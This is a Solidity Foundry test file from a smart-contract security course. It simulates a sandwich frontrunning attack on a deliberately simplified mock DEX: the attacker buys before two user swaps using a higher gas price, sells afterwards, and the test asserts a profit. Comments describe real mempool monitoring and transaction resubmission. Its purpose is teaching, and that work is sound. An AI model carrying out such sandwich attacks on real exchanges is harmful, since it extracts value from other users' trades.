// SCH Course Copyright Policy (C): DO-NOT-SHARE-WITH-ANYONE
// https://smartcontractshacking.com/#copyright-policy
pragma solidity ^0.8.13;

import "forge-std/Test.sol";
import "forge-std/console.sol";

/**
 * @title TestFR3 - Foundry Frontrunning Sandwich Attack Demo
 * @notice This test demonstrates a simplified version of sandwich attack frontrunning in Foundry
 * @dev This approach is limited compared to the Hardhat implementation which can:
 *      1. Directly access the mempool with eth_getBlockByNumber("pending", true)
 *      2. Extract real pending transactions
 *      3. Resubmit transactions with higher gas price
 *      4. Control mining order more precisely
 */
contract TestFR3 is Test {
    // Mock token contract for demonstration
    MockToken public token;
    MockDEX public dex;
    
    address public deployer;
    address public user1;
    address public user2;
    address public attacker;
    
    uint256 public attackerInitialBalance;
    
    function setUp() public {
        // Set up accounts
        deployer = makeAddr("deployer");
        user1 = makeAddr("user1");
        user2 = makeAddr("user2");
        attacker = makeAddr("attacker");
        
        vm.deal(deployer, 100 ether);
        vm.deal(user1, 10 ether);
        vm.deal(user2, 10 ether);
        vm.deal(attacker, 1 ether);
        
        // Deploy mock contracts
        vm.prank(deployer);
        token = new MockToken();
        
        vm.prank(deployer);
        dex = new MockDEX(address(token));
        
        // Add liquidity to DEX
        vm.prank(deployer);
        dex.addLiquidity{value: 50 ether}();
        
        // Store attacker's initial balance
        attackerInitialBalance = attacker.balance;
    }
    
    function testSimulatedSandwichAttack() public {
        console.log("\n=== SIMPLIFIED FOUNDRY SANDWICH FRONTRUNNING DEMO ===");
        console.log("Note: This is a simplified simulation. For true mempool monitoring");
        console.log("and transaction manipulation, Hardhat provides better tooling.");

        // In a real attack, the attacker would monitor the mempool for pending transactions
        // Since Foundry doesn't have direct mempool access like Hardhat's eth_getBlockByNumber("pending", true),
        // we'll simulate by just preparing the transaction data

        // Simulate creating the transaction data that would be in the mempool
        bytes memory userSwapData = abi.encodeWithSelector(
            dex.swap.selector
        );
        
        // Display the captured transaction data
        console.log("\n=== Transaction data that would be in mempool ===");
        console.logBytes(userSwapData);
        
        console.log("\n=== Attacker performing sandwich attack ===");
        
        // Gas prices for different transactions
        uint256 userGasPrice = 100 gwei;
        uint256 frontrunGasPrice = 150 gwei; // Higher than user to get mined first
        uint256 backrunGasPrice = 90 gwei;   // Lower than user but will be included after
        
        // Setting the gas prices
        vm.fee(userGasPrice); // Set the base fee
        
        // Step 1: Front-run - Buy tokens before the user (at a lower price)
        vm.txGasPrice(frontrunGasPrice);
        vm.prank(attacker);
        dex.buyTokens{value: 0.5 ether}();
        
        // Step 2: User transactions execute (pushing the price up)
        vm.txGasPrice(userGasPrice);
        
        // User 1's swap
        vm.prank(user1);
        dex.swap{value: 5 ether}();
        
        // User 2's swap
        vm.prank(user2);
        dex.swap{value: 5 ether}();
        
        // Step 3: Back-run - Sell tokens after the user (at a higher price)
        vm.txGasPrice(backrunGasPrice);
        vm.prank(attacker);
        dex.sellTokens();
        
        // Verify attacker made a profit
        uint256 profit = attacker.balance - attackerInitialBalance;
        console.log("\n=== Attack Results ===");
        console.log("Attacker's profit:", profit / 1e18, "ETH");
        
        // We expect the attacker to make a profit
        assertGt(attacker.balance, attackerInitialBalance);
        console.log("\nNote: In Hardhat, we can precisely control the mempool and mining order.");
        console.log("This Foundry simulation only demonstrates the concept, not the full attack flow.");
    }
}

// Simple mock token for demonstration
contract MockToken {
    mapping(address => uint256) public balanceOf;
    
    function mint(address to, uint256 amount) public {
        balanceOf[to] += amount;
    }
    
    function burn(address from, uint256 amount) public {
        require(balanceOf[from] >= amount, "Insufficient balance");
        balanceOf[from] -= amount;
    }
}

// Simple mock DEX for demonstration
contract MockDEX {
    MockToken public token;
    uint256 public ethPool;
    uint256 public tokenPool;
    
    constructor(address _token) {
        token = MockToken(_token);
        tokenPool = 1000000 ether; // Initial token liquidity
    }
    
    // Add liquidity
    function addLiquidity() external payable {
        ethPool += msg.value;
        token.mint(address(this), msg.value * 10); // 1 ETH = 10 tokens
        tokenPool += msg.value * 10;
    }
    
    // User swap function (simplified)
    function swap() external payable {
        require(msg.value > 0, "Must send ETH");
        
        // Calculate tokens to receive based on constant product formula
        uint256 tokensToReceive = (msg.value * tokenPool) / (ethPool + msg.value);
        
        // Update pools
        ethPool += msg.value;
        tokenPool -= tokensToReceive;
        
        // Transfer tokens to user
        token.mint(msg.sender, tokensToReceive);
    }
    
    // Buy tokens (for attacker)
    function buyTokens() external payable {
        require(msg.value > 0, "Must send ETH");
        
        // Calculate tokens to receive based on constant product formula
        uint256 tokensToReceive = (msg.value * tokenPool) / (ethPool + msg.value);
        
        // Update pools
        ethPool += msg.value;
        tokenPool -= tokensToReceive;
        
        // Transfer tokens to attacker
        token.mint(msg.sender, tokensToReceive);
    }
    
    // Sell tokens (for attacker)
    function sellTokens() external {
        uint256 tokenBalance = token.balanceOf(msg.sender);
        require(tokenBalance > 0, "No tokens to sell");
        
        // Calculate ETH to receive based on constant product formula
        uint256 ethToReceive = (tokenBalance * ethPool) / (tokenPool + tokenBalance);
        
        // Update pools
        tokenPool += tokenBalance;
        ethPool -= ethToReceive;
        
        // Burn tokens from attacker
        token.burn(msg.sender, tokenBalance);
        
        // Send ETH to attacker
        payable(msg.sender).transfer(ethToReceive);
    }
} 